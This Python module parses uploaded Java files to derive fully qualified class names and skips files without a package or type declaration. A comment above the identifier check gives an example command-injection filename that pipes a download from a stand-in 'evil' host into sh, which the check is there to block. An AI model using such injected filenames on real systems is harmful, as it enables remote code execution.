"""从 ``.java`` 解析模型类 FQCN，并扫描上传目录。"""

from __future__ import annotations

import re
from pathlib import Path
from typing import Callable, Optional, Sequence

from ..core.encoding import SourceEncoding, normalize_encoding

__all__ = [
    "extract_model_classes",
    "get_java_class_full_path",
    "preview_model_classes",
    "scan_java_files",
]

_PACKAGE_LINE_RE = re.compile(r"^package\s+([a-zA-Z0-9_.]+)\s*;")
_PACKAGE_DOC_RE = re.compile(r"^\s*package\s+([A-Za-z_][\w.]*)\s*;", re.MULTILINE)
_PUBLIC_TYPE_RE = re.compile(r"public\s+(?:class|interface|enum)\s+([a-zA-Z0-9_]+)")
_TYPE_RE = re.compile(r"\b(?:class|interface|enum|record)\s+[A-Za-z_]\w*")
_BLOCK_COMMENT_RE = re.compile(r"/\*.*?\*/", re.DOTALL)
#: 文件名回退为类名时的白名单：必须是合法 Java 标识符。
#: 否则 `X;curl evil|sh.java` 之类的文件名会被拼进远程 shell 命令（注入）。
_IDENTIFIER_RE = re.compile(r"^[A-Za-z_$][A-Za-z0-9_$]*$")


def get_java_class_full_path(
    java_file_path: str, *, encoding: str = "utf-8"
) -> str:
    """读出 package + 类型名，拼成 FQCN。

    - 有 package 且有类型声明 → ``ext.app.Foo``
    - 只有 package → ``ext.app.<文件名>``
    - 只有类型 / 都没有 → 文件名（无包）
    """
    path = Path(java_file_path)
    if not path.exists():
        raise FileNotFoundError(f"文件不存在: {java_file_path}")

    enc: SourceEncoding = normalize_encoding(encoding)
    content = path.read_text(encoding=enc, errors="replace")
    # 先去掉 /* */，否则文件头版权块的中间行会挡住 package 扫描
    code = _BLOCK_COMMENT_RE.sub(" ", content)
    package_name = None
    for line in code.splitlines():
        line = line.strip()
        if not line or line.startswith("//"):
            continue
        match = _PACKAGE_LINE_RE.match(line)
        if match:
            package_name = match.group(1)
        break

    match = _PUBLIC_TYPE_RE.search(content)
    if match:
        class_name = match.group(1)
    else:
        class_name = path.stem
        if not _IDENTIFIER_RE.match(class_name):
            raise ValueError(
                f"文件名不能作为类名（含 shell/Java 非法字符）: {path.name}"
            )
    return f"{package_name}.{class_name}" if package_name else class_name


def scan_java_files(root: Path, *, recursive: bool = True) -> list[Path]:
    root = Path(root)
    if not root.exists():
        return []
    iterator = root.rglob("*.java") if recursive else root.glob("*.java")
    files: list[Path] = []
    for path in sorted(iterator):
        name = path.name
        if name.startswith((".", "~$")) or name.endswith((".bak", ".orig", ".tmp")):
            continue
        if path.is_file():
            files.append(path)
    return files


def extract_model_classes(
    root: Path,
    *,
    encoding: str = "utf-8",
    on_warning: Optional[Callable[[str], None]] = None,
) -> tuple[list[str], list[dict]]:
    """解析目录：仅接受「有 package + 有类型声明」的文件。"""
    classes: list[str] = []
    seen: set[str] = set()
    warnings: list[dict] = []
    enc: SourceEncoding = normalize_encoding(encoding)

    def warn(message: str, name: str, reason: str) -> None:
        warnings.append({"file": name, "error": reason})
        if on_warning:
            on_warning(message)

    for path in scan_java_files(root):
        try:
            source = path.read_text(encoding=enc, errors="replace")
        except OSError as exc:
            warn(f"{path.name}: 读取失败（{exc}）", path.name, str(exc))
            continue

        if not _PACKAGE_DOC_RE.search(source):
            warn(
                f"{path.name}: 缺少 package 声明，无法确定模型类全路径，已跳过",
                path.name,
                "missing_package",
            )
            continue
        if not _TYPE_RE.search(source):
            warn(
                f"{path.name}: 未找到 class/interface/enum 声明，已跳过",
                path.name,
                "missing_type",
            )
            continue

        try:
            full_path = get_java_class_full_path(str(path))
        except Exception as exc:
            warn(f"{path.name}: 解析失败（{exc}）", path.name, str(exc))
            continue

        if not full_path or "." not in full_path or full_path in seen:
            continue
        seen.add(full_path)
        classes.append(full_path)

    if not classes and on_warning:
        on_warning(f"{Path(root)} 下未找到可建模的 .java 文件（含 package 声明）")
    return classes, warnings


def preview_model_classes(root: Path) -> Sequence[str]:
    classes, _ = extract_model_classes(root)
    return classes
